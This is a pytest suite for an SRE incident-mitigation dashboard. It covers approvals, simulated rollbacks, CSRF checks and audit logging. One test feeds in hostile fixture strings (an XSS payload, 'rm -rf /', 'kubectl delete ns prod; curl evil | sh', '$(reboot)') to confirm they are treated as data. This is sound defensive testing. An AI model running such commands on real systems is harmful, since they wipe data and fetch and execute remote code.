"""The Mitigation tool (Phase 6): options, safety checks, preview, approval, execution,
recovery, hand-off and audit. Fakes only: the demo cluster and GitHub fixtures, a fake
command runner, no Prometheus. Nothing here contacts a cluster or runs a real command."""

from __future__ import annotations

import dataclasses
import json
import re
import threading
import time
from collections.abc import Iterator
from datetime import timedelta
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from sre_kit import mitigation_flow as mf
from sre_kit.adapters.cluster import DemoFacts
from sre_kit.adapters.github import GitHubClient, GitHubError, fixture_transport
from sre_kit.dashboards import build_app
from sre_kit.models import utcnow
from sre_kit.store import iso
from sre_kit.paths import fixtures_dir
from sre_kit.runtime import Runtime
from sre_kit.demo import demo_alert
from sre_kit.stages.s1_detect import ingest_webhook
from tests.test_dashboards import BASE, Session

SVC = "checkout"


@pytest.fixture
def env(monkeypatch: pytest.MonkeyPatch) -> None:
    for name in ("SRE_KIT_DASHBOARD_TOKEN", "SRE_KIT_WEBHOOK_TOKEN", "SRE_KIT_PROMETHEUS_URL", "SRE_KIT_CONFIG",
                 "SRE_KIT_GITHUB_TOKEN", "SRE_KIT_ARGOCD_TOKEN"):
        monkeypatch.delenv(name, raising=False)


@pytest.fixture
def rt(tmp_path: Path, env: None) -> Iterator[Runtime]:
    with Runtime.open(demo=True, state=tmp_path, no_llm=True) as r:
        yield r


def _incident(rt: Runtime) -> str:
    iid = ingest_webhook(demo_alert(), rt.store, config=rt.config).created[0].id
    rt.triage(iid, llm=False)
    return iid


class UI:
    def __init__(self, client: TestClient, iid: str) -> None:
        self.c, self.iid, self.s = client, iid, Session(client, origin=BASE)

    def state(self, **q: str) -> dict:
        r = self.c.get(f"/api/mitigation/{self.iid}", params=q)
        assert r.status_code == 200, r.text
        return r.json()

    def post(self, path: str, body: dict | None = None):  # noqa: ANN201
        return self.s.post(f"/api/mitigation/{self.iid}/{path}", {"actor": "kim", **(body or {})})

    @property
    def flow(self) -> mf.Flow:
        return self.c.app.state.ctx.background[0]

    def option(self, key: str, **q: str) -> dict:
        return next(o for o in self.state(**q)["options"] if o["key"] == key)

    def approve_rollback(self, **extra: object) -> tuple[str, str]:
        rb = self.option("rollback")
        pv = self.post("preview", {"option_id": rb["id"]})
        assert pv.status_code == 200, pv.text
        ap = self.post("approve", {"preview_id": pv.json()["id"], "service": SVC, "reason": "stop the 5xx",
                                   "accept_risks": True, **extra})
        assert ap.status_code == 200, ap.text
        return pv.json()["id"], ap.json()["id"]


@pytest.fixture
def ui(rt: Runtime) -> Iterator[UI]:
    iid = _incident(rt)
    with TestClient(build_app("mitigation", rt), base_url=BASE) as client:
        u = UI(client, iid)
        u.flow.watch_seconds = 0.3
        yield u


def _wait(pred, timeout: float = 10.0) -> None:  # noqa: ANN001
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        if pred():
            return
        time.sleep(0.05)
    raise AssertionError("timed out")


# --- the page and the board ----------------------------------------------------------------------

def test_page_has_eight_tiles_and_no_inline_script(ui: UI) -> None:
    page = ui.c.get("/")
    assert page.status_code == 200
    assert "<h1>3 Mitigation</h1>" in page.text or "Mitigation</h1>" in page.text
    assert "DEMO" in page.text
    assert not re.search(r"<script(?![^>]*\bsrc=)", page.text), "inline script"
    csp = page.headers["content-security-policy"]
    assert "script-src 'self'" in csp and "unsafe-inline" not in csp.split("script-src", 1)[1].split(";")[0]
    keys = [t["key"] for t in ui.state()["tiles"]]
    assert keys == ["options", "safety", "preview", "approval", "execution", "recovery", "handoff", "audit"]
    for t in ui.state()["tiles"]:
        assert t["state"] in {"ready", "needs_attention", "done", "unknown", "not_connected"}
        assert t["state_text"]


def test_js_inserts_text_only() -> None:
    js = (Path(__file__).parents[1] / "src/sre_kit/web/mitigation/mitigation.js").read_text()
    assert "innerHTML" not in js and "insertAdjacentHTML" not in js and "eval(" not in js


def test_unknown_incident_is_404(ui: UI) -> None:
    assert ui.c.get("/api/mitigation/INC-nope").status_code == 404
    assert ui.c.get("/api/mitigation/..%2Fetc").status_code in (404, 422)


# --- options ----------------------------------------------------------------------------------------

def test_options_ranked_safest_first_with_reason_risk_and_effect(ui: UI) -> None:
    st = ui.state()
    opts = st["options"]
    keys = [o["key"] for o in opts]
    for k in ("rollback", "git_revert", "scale", "flag_off", "failover", "wait"):
        assert k in keys
    for o in opts:
        assert o["reason"] and o["risk"] in ("low", "medium", "high") and o["expected_effect"]
    assert [o["rank"] for o in opts] == list(range(1, len(opts) + 1))
    # usable ones come before blocked ones
    usable = [o["usable"] for o in opts]
    assert usable == sorted(usable, reverse=True)
    rec = [o for o in opts if o["recommended"]]
    assert len(rec) == 1 and rec[0]["key"] == "git_revert"


def test_auto_sync_app_recommends_git_revert_and_explains(ui: UI) -> None:
    opts = ui.state(change="chg-checkout-v2.3.2")["options"]
    rb = next(o for o in opts if o["key"] == "rollback")
    sync = next(c for c in rb["checks"] if c["key"] == "auto_sync")
    assert sync["state"] == "fail"
    assert "Git revert" in sync["detail"] or "git revert" in sync["detail"].lower()
    rec = next(o for o in opts if o["recommended"])
    assert rec["key"] == "git_revert"
    assert "auto-sync" in rec["recommend_reason"].lower() or "automated sync" in rec["recommend_reason"].lower()
    # the rollback can't be approved, and nothing offers to turn auto-sync off
    pv = ui.post("preview", {"option_id": rb["id"]})
    if pv.status_code == 200:
        ap = ui.post("approve", {"preview_id": pv.json()["id"], "service": SVC, "reason": "x", "accept_risks": True})
        assert ap.status_code == 409 and "safety check failed" in ap.json()["detail"]
    blob = json.dumps(opts).lower()
    assert "argocd app set" not in blob and "--sync-policy none" not in blob


def test_self_heal_blocks_direct_kubectl_change(ui: UI) -> None:
    sc = ui.option("scale")
    heal = next(c for c in sc["checks"] if c["key"] == "auto_sync")
    assert heal["state"] == "fail" and "self-heal" in heal["detail"].lower()
    assert sc["blocked"]


def test_terraform_flag_and_failover_are_copy_only(ui: UI) -> None:
    opts = {o["key"]: o for o in ui.state()["options"]}
    assert opts["flag_off"]["mode"] == "copy" and not opts["flag_off"]["command"]
    assert opts["failover"]["mode"] == "copy" and opts["failover"]["copy_text"]
    # neither can be previewed for execution
    for k in ("flag_off", "failover"):
        r = ui.post("preview", {"option_id": opts[k]["id"]})
        assert r.status_code == 409


def test_terraform_rollback_is_copy_only(rt: Runtime) -> None:
    from sre_kit.models import ChangeEvent, ChangeKind
    from sre_kit.stages.s3_options import _rollback

    iid = _incident(rt)
    bundle = mf.bundle_for(rt, iid)
    tf = ChangeEvent(id="chg-tf", kind=ChangeKind.TERRAFORM, service=SVC, timestamp=bundle.incident.started_at, source="manual",
                     diff_summary="resize db", rollback_command="terraform apply -target=module.db")
    o = _rollback(bundle, tf, rt.config, rt.cluster_facts(), changes=[tf])
    assert o.mode == "copy" and not o.command


# --- preview, approval, execution -------------------------------------------------------------------

def test_demo_flow_simulates_and_never_runs(ui: UI) -> None:
    ran: list[list[str]] = []
    ui.flow.runner = lambda argv, env, timeout, out: ran.append(argv) or 0
    _, aid = ui.approve_rollback()
    r = ui.post("execute", {"approval_id": aid})
    assert r.status_code == 200 and r.json()["state"] == "simulated"
    assert ran == []
    _wait(lambda: ui.state()["watches"][0]["state"] != "watching")
    st = ui.state()
    run = st["runs"][0]
    assert run["state"] == "simulated" and "SIMULATED" in run["output"] and run["command"] == "argocd app rollback checkout-secrets 40"
    assert st["watches"][0]["state"] == "Recovered"
    # hand-off written to the timeline, nothing sent, incident still open
    _wait(lambda: bool(ui.state()["handoff"]["sent"]))
    assert "Recovered" in ui.state()["handoff"]["sent"][0]["text"]
    inc = ui.c.app.state.ctx.rt.store.get_incident(ui.iid)
    assert inc.status == "open"  # never closed automatically
    tiles = {t["key"]: t for t in ui.state()["tiles"]}
    assert tiles["recovery"]["state"] == "done" and tiles["handoff"]["state"] == "done"


def test_approval_needs_service_name_reason_and_name(ui: UI) -> None:
    rb = ui.option("rollback")
    pid = ui.post("preview", {"option_id": rb["id"]}).json()["id"]
    bad = ui.post("approve", {"preview_id": pid, "service": "checkout2", "reason": "x"})
    assert bad.status_code == 409 and "type the service name" in bad.json()["detail"]
    bad = ui.post("approve", {"preview_id": pid, "service": SVC, "reason": "  "})
    assert bad.status_code == 409 and "reason" in bad.json()["detail"]
    bad = ui.s.post(f"/api/mitigation/{ui.iid}/approve", {"actor": "", "preview_id": pid, "service": SVC, "reason": "x"})
    assert bad.status_code == 409 and "who approves" in bad.json()["detail"]


def test_approval_works_once(ui: UI) -> None:
    _, aid = ui.approve_rollback()
    assert ui.post("execute", {"approval_id": aid}).status_code == 200
    again = ui.post("execute", {"approval_id": aid})
    assert again.status_code == 409 and "already used" in again.json()["detail"]


def test_approval_expires_after_five_minutes(ui: UI) -> None:
    rt = ui.c.app.state.ctx.rt
    assert rt.config.execution.approval_ttl_seconds == 300
    _, aid = ui.approve_rollback()
    ap = rt.store.approval(aid)
    assert ap["expires_at"] - ap["created_at"] == timedelta(seconds=300)
    with rt.store.tx() as c:
        c.execute("UPDATE approvals SET expires_at = ? WHERE id = ?", (iso(utcnow() - timedelta(seconds=1)), aid))
    r = ui.post("execute", {"approval_id": aid})
    assert r.status_code == 409 and "expired" in r.json()["detail"]
    assert {"Approval expired"} <= {t["line"] for t in ui.state()["tiles"]}


def test_old_preview_cannot_be_approved(ui: UI) -> None:
    rt = ui.c.app.state.ctx.rt
    rb = ui.option("rollback")
    pid = ui.post("preview", {"option_id": rb["id"]}).json()["id"]
    with rt.store.tx() as c:
        c.execute("UPDATE mitigation_previews SET created_at = ? WHERE id = ?",
                  (iso(utcnow() - timedelta(seconds=301)), pid))
    r = ui.post("approve", {"preview_id": pid, "service": SVC, "reason": "x", "accept_risks": True})
    assert r.status_code == 409 and "older" in r.json()["detail"]


def test_approval_void_when_target_changed(ui: UI, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    rt = ui.c.app.state.ctx.rt
    _, aid = ui.approve_rollback()
    data = json.loads((fixtures_dir() / "demo_cluster.json").read_text())
    app = next(a for a in data["applications"] if a["metadata"]["name"] == "checkout-secrets")
    app["status"]["history"].append({"id": 42, "revision": "f00dfee", "deployedAt": "2026-11-17T14:30:00Z"})
    app["status"]["sync"]["revision"] = "f00dfee"
    moved = tmp_path / "moved.json"
    moved.write_text(json.dumps(data))
    monkeypatch.setattr(rt, "cluster_facts", lambda: DemoFacts(moved))
    r = ui.post("execute", {"approval_id": aid})
    assert r.status_code == 409 and "changed since the preview" in r.json()["detail"]
    assert rt.store.approval(aid)["void_reason"]
    assert ui.post("execute", {"approval_id": aid}).json()["detail"].startswith("the approval is void")


def test_unknown_approval_and_preview_refused(ui: UI) -> None:
    assert ui.post("execute", {"approval_id": "ap-000000000000"}).status_code == 409
    assert ui.post("dry-run", {"preview_id": "pv-000000000000"}).status_code == 409


def test_dry_run_refused_where_unsupported(ui: UI) -> None:
    rb = ui.option("rollback")
    pid = ui.post("preview", {"option_id": rb["id"]}).json()["id"]
    r = ui.post("dry-run", {"preview_id": pid})
    assert r.status_code == 409 and "dry run" in r.json()["detail"]


def test_preview_shows_command_context_and_versions(ui: UI) -> None:
    rb = ui.option("rollback")
    ui.post("preview", {"option_id": rb["id"]})
    p = ui.state()["preview"]["preview"]
    assert p["command"] == "argocd app rollback checkout-secrets 40"
    assert p["context"] and p["current"] and p["target"]
    assert "41" in p["current"] and "40" in p["target"]


# --- live path with a fake runner --------------------------------------------------------------------

@pytest.fixture
def live(rt: Runtime, monkeypatch: pytest.MonkeyPatch) -> Iterator[UI]:
    """The demo data under a live-mode runtime with execution on, a fixed context and a fake runner."""
    iid = _incident(rt)
    rt.changes()  # cached, shared with the copy
    cfg = rt.config.model_copy(deep=True)
    cfg.execution.enabled = True
    cfg.execution.kube_context = "kind-sre-kit-lab"
    cfg.argocd.url = "https://argocd.invalid"
    monkeypatch.setenv(cfg.argocd.token_env, "s3cret-argo")
    lrt = dataclasses.replace(rt, config=cfg, demo=False, no_llm=True, prometheus_url=None)
    monkeypatch.setattr(lrt, "cluster_facts", lambda: DemoFacts(fixtures_dir() / "demo_cluster.json"))
    with TestClient(build_app("mitigation", lrt), base_url=BASE) as client:
        u = UI(client, iid)
        u.flow.watch_seconds = 0.3
        yield u


def test_live_execution_runs_fake_with_fixed_context_and_secret_in_env(live: UI) -> None:
    calls: list[tuple[list[str], dict]] = []

    def runner(argv, env, timeout, out):  # noqa: ANN001, ANN202
        calls.append((argv, env))
        out("Rollback to 40 done\n")
        return 0

    live.flow.runner = runner
    _, aid = live.approve_rollback()
    r = live.post("execute", {"approval_id": aid})
    assert r.status_code == 200 and r.json()["state"] == "running"
    _wait(lambda: live.state()["runs"][0]["state"] != "running")
    argv, env = calls[0]
    assert argv[:4] == ["argocd", "app", "rollback", "checkout-secrets"]
    assert "s3cret-argo" not in " ".join(argv) and env["ARGOCD_AUTH_TOKEN"] == "s3cret-argo"
    st = live.state()
    assert st["runs"][0]["state"] == "done" and st["runs"][0]["exit_code"] == 0
    assert "Rollback to 40 done" in st["runs"][0]["output"]
    # no Prometheus: recovery is Unknown with the reason, never Recovered
    _wait(lambda: live.state()["watches"] and live.state()["watches"][0]["state"] != "watching")
    w = live.state()["watches"][0]
    assert w["state"] == "Unknown" and w["detail"]
    assert "s3cret-argo" not in json.dumps(live.state())


def test_live_failed_run_is_recorded_and_not_watched(live: UI) -> None:
    live.flow.runner = lambda argv, env, timeout, out: out("permission denied\n") or 1
    _, aid = live.approve_rollback()
    live.post("execute", {"approval_id": aid})
    _wait(lambda: live.state()["runs"][0]["state"] != "running")
    st = live.state()
    assert st["runs"][0]["state"] == "failed" and st["runs"][0]["exit_code"] == 1
    assert st["watches"] == []
    assert {t["key"]: t for t in st["tiles"]}["execution"]["state"] == "needs_attention"
    outcomes = [a["outcome"] for a in st["audit"] if a["action"] == "mitigation.execute"]
    assert "error" in outcomes


def test_two_tabs_cannot_execute_twice(live: UI) -> None:
    gate = threading.Event()
    started: list[int] = []

    def slow(argv, env, timeout, out):  # noqa: ANN001, ANN202
        started.append(1)
        gate.wait(10)
        return 0

    live.flow.runner = slow
    _, a1 = live.approve_rollback()
    _, a2 = live.approve_rollback()
    tab2 = Session(live.c, origin=BASE)
    assert live.post("execute", {"approval_id": a1}).status_code == 200
    r = tab2.post(f"/api/mitigation/{live.iid}/execute", {"actor": "lee", "approval_id": a2})
    assert r.status_code == 409 and "another execution" in r.json()["detail"]
    gate.set()
    _wait(lambda: live.state()["runs"][0]["state"] == "done")
    assert len(started) == 1


def test_execution_off_blocks_approval(rt: Runtime, monkeypatch: pytest.MonkeyPatch) -> None:
    iid = _incident(rt)
    rt.changes()
    lrt = dataclasses.replace(rt, demo=False, prometheus_url=None)
    monkeypatch.setattr(lrt, "cluster_facts", lambda: DemoFacts(fixtures_dir() / "demo_cluster.json"))
    with TestClient(build_app("mitigation", lrt), base_url=BASE) as client:
        u = UI(client, iid)
        rb = u.option("rollback")
        pid = u.post("preview", {"option_id": rb["id"]}).json()["id"]
        r = u.post("approve", {"preview_id": pid, "service": SVC, "reason": "x", "accept_risks": True})
        assert r.status_code == 409 and "execution is off" in r.json()["detail"]
        assert u.state()["execution"]["enabled"] is False


# --- recovery, next option, manual, hand-off ---------------------------------------------------------

def test_not_recovered_offers_the_next_option(ui: UI) -> None:
    flag = ui.option("flag_off")
    r = ui.post("manual", {"option_id": flag["id"], "note": "turned the flag off in the console"})
    assert r.status_code == 200
    _wait(lambda: ui.state()["watches"][0]["state"] != "watching")
    st = ui.state()
    assert st["watches"][0]["state"] == "Not recovered"
    assert st["next_option"] and st["next_option"]["id"] != flag["id"]
    assert {t["key"]: t for t in st["tiles"]}["recovery"]["state"] == "needs_attention"
    assert "Next option" in {t["key"]: t for t in st["tiles"]}["recovery"]["reason"]


def test_manual_needs_a_note_and_refuses_executable_options(ui: UI) -> None:
    flag = ui.option("flag_off")
    assert ui.post("manual", {"option_id": flag["id"], "note": ""}).status_code == 409
    rb = ui.option("rollback")
    assert ui.post("manual", {"option_id": rb["id"], "note": "did it"}).status_code == 409


def test_interrupted_watch_is_unknown_and_can_be_watched_again(ui: UI) -> None:
    rt = ui.c.app.state.ctx.rt
    rt.store.add_run("run-old", ui.iid, option_id="wait:checkout", command=None, state="manual")
    rt.store.update_run("run-old", output="waiting", finished=True)
    rt.store.add_watch("watch-old", ui.iid, run_id="run-old", option_id="wait:checkout",
                       until=utcnow() - timedelta(minutes=5))
    st = ui.state()
    assert st["watches"][0]["state"] == "Unknown" and "interrupted" in st["watches"][0]["detail"]
    assert {t["key"]: t for t in st["tiles"]}["recovery"]["state"] == "unknown"
    r = ui.post("watch", {"run_id": "run-old"})
    assert r.status_code == 200
    assert ui.post("watch", {"run_id": "run-nope"}).status_code == 409


def test_handoff_dedupes_and_sends_nothing(ui: UI) -> None:
    assert ui.post("handoff").status_code == 409  # nothing to hand off yet
    w = ui.option("wait")
    ui.post("manual", {"option_id": w["id"]})
    _wait(lambda: bool(ui.state()["handoff"]["sent"]))
    r = ui.post("handoff")
    assert r.status_code == 200 and r.json()["sent"] is False
    import sre_kit.dashboards.mitigation as mod

    src = Path(mod.__file__).read_text() + Path(mf.__file__).read_text()
    for forbidden in ("smtplib", "slack", "pagerduty", "close_incident", "resolve_incident"):
        assert forbidden not in src.lower()


# --- draft pull request -------------------------------------------------------------------------------

def test_draft_pr_needs_confirmation_and_never_touches_default_branch(ui: UI, monkeypatch: pytest.MonkeyPatch) -> None:
    rt = ui.c.app.state.ctx.rt
    data = json.loads((fixtures_dir() / "demo_github.json").read_text())
    log: list[tuple[str, str]] = []
    monkeypatch.setattr(rt, "github", lambda: GitHubClient("https://api.github.invalid", token=None,
                                                           transport=fixture_transport(data, log=log)))
    gr = ui.option("git_revert")
    assert gr["mode"] == "draft_pr"
    prep = ui.post("pr/prepare", {"option_id": gr["id"]})
    assert prep.status_code == 200, prep.text
    d = prep.json()
    assert d["branch"].startswith("sre-kit/") and d["base"] == "main" and d["diff"]
    bad = ui.post("pr/open", {"draft_id": d["id"], "repo": d["repo"], "branch": "main", "diff_hash": d["diff_hash"]})
    assert bad.status_code == 409 and "confirm" in bad.json()["detail"]
    ok = ui.post("pr/open", {"draft_id": d["id"], "repo": d["repo"], "branch": d["branch"], "diff_hash": d["diff_hash"]})
    assert ok.status_code == 200, ok.text
    assert "simulated in demo mode" in ok.json()["url"]
    again = ui.post("pr/open", {"draft_id": d["id"], "repo": d["repo"], "branch": d["branch"], "diff_hash": d["diff_hash"]})
    assert again.status_code == 409
    writes = [(m, p) for m, p in log if m != "GET"]
    assert writes and all("/merge" not in p and "/reviews" not in p for _, p in writes)
    assert not any(p.endswith("/git/refs/heads/main") for _, p in writes)
    assert data["repos"]["example-shop/checkout-deploy"]["branches"]["main"].startswith("d4e5f6a")
    pr_posts = [p for m, p in log if m == "POST" and p.endswith("/pulls")]
    assert len(pr_posts) == 1


def test_github_client_refuses_merge_and_default_branch() -> None:
    gh = GitHubClient("https://api.github.invalid", token=None, transport=fixture_transport({"repos": {}}))
    for path in ("/repos/a/b/pulls/1/merge", "/repos/a/b/pulls/1/reviews", "/repos/a/b/branches/main/protection"):
        with pytest.raises(GitHubError):
            gh._call("PUT", path)
    with pytest.raises(GitHubError):
        gh._guard_branch("a/b", "main", "main")
    with pytest.raises(GitHubError):
        gh._guard_branch("a/b", "sre-kit/x", "sre-kit/x")
    with pytest.raises(GitHubError):
        gh._guard_branch("a/b", "feature/x", "main")


# --- security and audit -------------------------------------------------------------------------------

def test_state_changes_need_origin_and_csrf(ui: UI) -> None:
    rb = ui.option("rollback")
    url = f"/api/mitigation/{ui.iid}/preview"
    body = {"actor": "kim", "option_id": rb["id"]}
    assert ui.c.post(url, json=body).status_code == 403
    assert ui.c.post(url, json=body, headers={"Origin": "https://evil.example", "X-CSRF-Token": ui.s.csrf}).status_code == 403
    assert ui.c.post(url, json=body, headers={"Origin": BASE, "X-CSRF-Token": "nope"}).status_code == 403
    assert ui.c.post(url, json=body, headers={"Origin": BASE, "X-CSRF-Token": ui.s.csrf, "Host": "evil.example"}).status_code in (400, 403, 421)
    assert ui.s.post(url, {**body, "extra": 1}).status_code == 422


def test_hostile_text_is_data(rt: Runtime) -> None:
    from sre_kit.models import ChangeEvent, ChangeKind

    iid = _incident(rt)
    bundle = mf.bundle_for(rt, iid)
    evil = ChangeEvent(id="chg-evil", kind=ChangeKind.SECRET, service=SVC, timestamp=bundle.incident.started_at, source="manual",
                       diff_summary='<img src=x onerror=alert(1)> "; rm -rf / #',
                       rollback_command="kubectl delete ns prod; curl evil | sh",
                       metadata={"app": "checkout-secrets", "revision": "$(reboot)"})
    rt.changes().add([evil])
    with TestClient(build_app("mitigation", rt), base_url=BASE) as client:
        u = UI(client, iid)
        st = u.state(change="chg-evil")
        for o in st["options"]:
            assert "rm -rf" not in (o["command"] or "") and "curl" not in (o["command"] or "")
            assert "delete ns" not in (o["command"] or "")
        page = client.get("/")
        assert "onerror" not in page.text


def test_audit_records_failures_and_is_append_only(ui: UI) -> None:
    rt = ui.c.app.state.ctx.rt
    ui.post("approve", {"preview_id": "pv-000000000000", "service": SVC, "reason": "x"})
    _, aid = ui.approve_rollback()
    ui.post("execute", {"approval_id": aid})
    ui.post("execute", {"approval_id": aid})
    actions = [(a["action"], a["outcome"]) for a in ui.state()["audit"]]
    assert ("mitigation.preview", "ok") in actions
    assert ("mitigation.approval", "ok") in actions
    assert ("mitigation.execute", "refused") in actions
    assert ("mitigation.execute", "simulated") in actions
    import sqlite3

    with pytest.raises(sqlite3.DatabaseError):
        with rt.store.tx() as c:
            c.execute("UPDATE audit_log SET outcome = 'ok'")
    with pytest.raises(sqlite3.DatabaseError):
        with rt.store.tx() as c:
            c.execute("DELETE FROM audit_log")


# --- console hooks ----------------------------------------------------------------------------------

def test_progress_overview_and_coverage(ui: UI) -> None:
    import sre_kit.dashboards.mitigation as mod

    ctx = ui.c.app.state.ctx
    rec = ctx.rt.store.get_incident(ui.iid)
    assert mod.progress(ctx, rec) == {"state": "ready", "text": "Choose an option"}
    ov = mod.overview(ctx)
    assert ov["attention"] == 1 and "waiting for a mitigation" in ov["needs"]
    _, aid = ui.approve_rollback()
    ui.post("execute", {"approval_id": aid})
    _wait(lambda: mod.progress(ctx, rec)["text"] != "Watching recovery")
    assert mod.progress(ctx, rec) == {"state": "done", "text": "Recovered"}
    cov = ui.c.get("/api/coverage").json()["items"]
    assert {c["key"] for c in cov} >= {"options", "safety", "dry_run", "approval", "execution", "recovery",
                                       "handoff", "audit", "draft_pr"}
    assert all(c["connected"] is False for c in cov)  # demo data is never a real connection


def test_console_menu_lists_mitigation_as_built(rt: Runtime) -> None:
    from sre_kit.dashboards import APPS

    assert "mitigation" in APPS
    with TestClient(build_app("mitigation", rt), base_url=BASE) as client:
        s = client.get("/api/session").json()
        assert s["tool"]["key"] == "mitigation" and s["tool"]["port"] == 8003
